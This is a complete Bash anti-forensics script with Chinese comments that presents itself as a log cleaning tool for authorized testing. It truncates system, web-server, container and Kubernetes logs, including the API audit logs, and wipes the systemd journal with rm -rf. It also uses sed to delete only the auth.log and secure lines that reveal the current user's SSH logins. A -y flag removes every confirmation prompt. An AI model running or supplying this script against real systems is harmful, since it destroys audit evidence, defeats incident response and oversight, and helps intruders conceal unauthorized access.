#!/bin/bash
# ============================================================
# 日志清理工具
# 用途: 清除系统日志、容器日志中的操作痕迹
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "[*] $*"; }

# 是否需要确认 (1=确认, 0=自动执行)
INTERACTIVE="${INTERACTIVE:-1}"

# ============================================================
# 确认函数
# ============================================================
confirm() {
    local msg="$1"
    if [ "$INTERACTIVE" = "0" ]; then
        return 0
    fi
    read -rp "$(echo -e "${YELLOW}[?]${NC} ${msg} [y/N] ")" answer
    case "$answer" in
        [Yy]*|[Yy][Ee][Ss]) return 0 ;;
        *) return 1 ;;
    esac
}

# ============================================================
# 清理系统日志 (/var/log/*)
# ============================================================
clean_system_logs() {
    log_step "=== 清理系统日志 ==="

    local log_files=(
        "/var/log/syslog" "/var/log/syslog.1"
        "/var/log/messages" "/var/log/messages.1"
        "/var/log/auth.log" "/var/log/auth.log.1"
        "/var/log/secure" "/var/log/secure.1"
        "/var/log/kern.log" "/var/log/kern.log.1"
        "/var/log/daemon.log" "/var/log/daemon.log.1"
        "/var/log/debug" "/var/log/debug.1"
        "/var/log/user.log" "/var/log/user.log.1"
        "/var/log/mail.log" "/var/log/mail.log.1"
        "/var/log/cron.log" "/var/log/cron.log.1"
        "/var/log/boot.log"
        "/var/log/dmesg" "/var/log/dmesg.0"
    )

    local cleaned=0
    for logfile in "${log_files[@]}"; do
        if [ -f "$logfile" ] && [ -r "$logfile" ]; then
            if confirm "清理 ${logfile}?"; then
                : > "$logfile" 2>/dev/null || {
                    dd if=/dev/null of="$logfile" 2>/dev/null || true
                }
                log_info "已截断: ${logfile}"
                cleaned=$((cleaned + 1))
            fi
        fi
    done

    log_info "系统日志清理完成 (处理了 ${cleaned} 个文件)"
}

# ============================================================
# 清理认证日志 (selective / pattern-based)
# ============================================================
clean_auth_logs() {
    log_step "=== 清理认证日志 ==="

    local my_user
    my_user=$(whoami 2>/dev/null) || my_user="unknown"
    local my_ip
    my_ip=$(who am i 2>/dev/null | awk '{print $5}' | tr -d '()') || my_ip=""

    log_info "当前用户: ${my_user}, IP: ${my_ip:-未知}"

    # /var/log/auth.log (Debian/Ubuntu)
    local auth_log="/var/log/auth.log"
    if [ -f "$auth_log" ] && [ -r "$auth_log" ]; then
        if confirm "选择性删除 ${auth_log} 中的记录?"; then
            if [ -n "$my_user" ] && command -v sed &>/dev/null; then
                log_step "删除包含 '${my_user}' 的行..."
                sed -i "/${my_user}/d" "$auth_log" 2>/dev/null || true
                sed -i '/sshd.*Accepted/d' "$auth_log" 2>/dev/null || true
                sed -i '/sshd.*session opened/d' "$auth_log" 2>/dev/null || true
                log_info "选择性删除完成"
            else
                if confirm "无法选择性删除，完全截断 ${auth_log}?"; then
                    : > "$auth_log" 2>/dev/null || true
                    log_info "已完全截断"
                fi
            fi
        fi
    fi

    # /var/log/secure (RHEL/CentOS)
    local secure_log="/var/log/secure"
    if [ -f "$secure_log" ] && [ -r "$secure_log" ]; then
        if confirm "清理 ${secure_log}?"; then
            if command -v sed &>/dev/null; then
                sed -i "/${my_user}/d" "$secure_log" 2>/dev/null || true
                sed -i '/sshd.*Accepted/d' "$secure_log" 2>/dev/null || true
                log_info "已选择性清理 ${secure_log}"
            else
                : > "$secure_log" 2>/dev/null || true
            fi
        fi
    fi
}

# ============================================================
# 清理容器运行时日志
# ============================================================
clean_container_logs() {
    log_step "=== 清理容器运行时日志 ==="

    if confirm "清理 Docker 容器日志?"; then
        local docker_log_dirs=(
            "/var/lib/docker/containers"
            "/var/log/docker"
            "/var/log/containers"
        )

        for dir in "${docker_log_dirs[@]}"; do
            if [ -d "$dir" ]; then
                log_info "处理 Docker 日志目录: ${dir}"
                find "$dir" -name "*.log" -type f 2>/dev/null | while read -r logfile; do
                    : > "$logfile" 2>/dev/null || true
                done
                find "$dir" -name "*-json.log" -type f 2>/dev/null | while read -r logfile; do
                    : > "$logfile" 2>/dev/null || true
                done
                log_info "Docker 日志清理完成: ${dir}"
            fi
        done
    fi

    # containerd 日志
    if confirm "清理 containerd 日志?"; then
        local containerd_logs=("/var/log/containerd" "/var/log/containers")
        for dir in "${containerd_logs[@]}"; do
            if [ -d "$dir" ]; then
                find "$dir" -name "*.log" -type f 2>/dev/null | while read -r logfile; do
                    : > "$logfile" 2>/dev/null || true
                done
                log_info "已清理 containerd 日志: ${dir}"
            fi
        done
    fi

    # 清理 systemd journal (Docker/containerd 守护进程日志)
    if command -v journalctl &>/dev/null; then
        if confirm "清理 systemd journal 中的容器相关日志?"; then
            journalctl --vacuum-time=1s --unit=docker* 2>/dev/null || true
            journalctl --vacuum-time=1s --unit=containerd* 2>/dev/null || true
            log_info "systemd journal 容器日志已清理"
        fi
    fi
}

# ============================================================
# 清理 Kubernetes 日志
# ============================================================
clean_k8s_logs() {
    log_step "=== 清理 Kubernetes 日志 ==="

    local k8s_logs=(
        "/var/log/kubelet.log"
        "/var/log/kube-apiserver.log"
        "/var/log/kube-controller-manager.log"
        "/var/log/kube-scheduler.log"
        "/var/log/kube-proxy.log"
    )

    for logfile in "${k8s_logs[@]}"; do
        if [ -f "$logfile" ]; then
            if confirm "清理 ${logfile}?"; then
                : > "$logfile" 2>/dev/null || true
                log_info "已清理: ${logfile}"
            fi
        fi
    done

    local audit_logs=(
        "/var/log/kubernetes/audit/audit.log"
        "/var/log/kube-apiserver-audit.log"
    )
    for logfile in "${audit_logs[@]}"; do
        if [ -f "$logfile" ]; then
            if confirm "清理审计日志 ${logfile}?"; then
                : > "$logfile" 2>/dev/null || true
                log_info "已清理审计日志: ${logfile}"
            fi
        fi
    done
}

# ============================================================
# 清理 journalctl
# ============================================================
clean_journalctl() {
    log_step "=== 清理 systemd journal ==="

    if ! command -v journalctl &>/dev/null; then
        log_warn "journalctl 不可用"
        return 0
    fi

    echo "当前 journal 使用空间:"
    journalctl --disk-usage 2>/dev/null || true

    if confirm "清理所有 systemd journal 日志?"; then
        journalctl --vacuum-size=1K 2>/dev/null || true
        journalctl --vacuum-time=1s 2>/dev/null || true
        log_info "journal vacuum 完成"

        if [ -d /var/log/journal ]; then
            if confirm "直接删除 journal 文件目录内容?"; then
                rm -rf /var/log/journal/* 2>/dev/null || true
                log_info "journal 文件已删除"
            fi
        fi

        if [ -d /run/log/journal ]; then
            rm -rf /run/log/journal/* 2>/dev/null || true
            log_info "volatile journal 已清理"
        fi
    fi
}

# ============================================================
# 清理应用日志
# ============================================================
clean_app_logs() {
    log_step "=== 清理应用日志 ==="

    local nginx_logs=("/var/log/nginx/access.log" "/var/log/nginx/error.log" "/var/log/nginx/access.log.1")
    for logfile in "${nginx_logs[@]}"; do
        if [ -f "$logfile" ]; then
            if confirm "清理 ${logfile}?"; then
                : > "$logfile" 2>/dev/null || true
                log_info "已清理: ${logfile}"
            fi
        fi
    done

    local apache_logs=(
        "/var/log/apache2/access.log" "/var/log/apache2/error.log"
        "/var/log/httpd/access_log" "/var/log/httpd/error_log"
    )
    for logfile in "${apache_logs[@]}"; do
        if [ -f "$logfile" ]; then
            if confirm "清理 ${logfile}?"; then
                : > "$logfile" 2>/dev/null || true
                log_info "已清理: ${logfile}"
            fi
        fi
    done
}

# ============================================================
# 列出当前日志状态 (审计用途)
# ============================================================
audit_logs() {
    log_step "=== 日志审计 - 当前日志文件状态 ==="

    echo ""
    echo "  [审计] 日志目录内容:"
    if [ -d /var/log ]; then
        find /var/log -type f -name "*.log" -o -name "*.log.*" 2>/dev/null | head -50 | while read -r f; do
            local size
            size=$(stat -c%s "$f" 2>/dev/null || echo "0")
            local mtime
            mtime=$(stat -c%y "$f" 2>/dev/null || echo "unknown")
            printf "  %-60s %10s bytes  %s\n" "$f" "$size" "$mtime"
        done
    fi

    echo ""
    echo "  [审计] systemd journal:"
    journalctl --disk-usage 2>/dev/null || echo "  journalctl 不可用"
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo "============================================"
    echo "  日志清理工具"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    if [ "${1:-}" = "-y" ] || [ "${1:-}" = "--yes" ]; then
        INTERACTIVE=0
        shift
    fi

    local mode="${1:-all}"

    case "$mode" in
        system)      clean_system_logs ;;
        auth)        clean_auth_logs ;;
        container)   clean_container_logs ;;
        k8s)         clean_k8s_logs ;;
        journal)     clean_journalctl ;;
        app)         clean_app_logs ;;
        audit)       audit_logs ;;
        all)
            clean_system_logs
            echo ""
            clean_auth_logs
            echo ""
            clean_container_logs
            echo ""
            clean_k8s_logs
            echo ""
            clean_journalctl
            echo ""
            clean_app_logs
            ;;
        *)
            echo "用法: $0 [-y] [模式]"
            echo "  -y         - 非交互模式，自动确认"
            echo "  模式: system, auth, container, k8s, journal, app, audit, all"
            exit 1
            ;;
    esac

    echo ""
    log_info "日志清理操作完成"
}

main "$@"
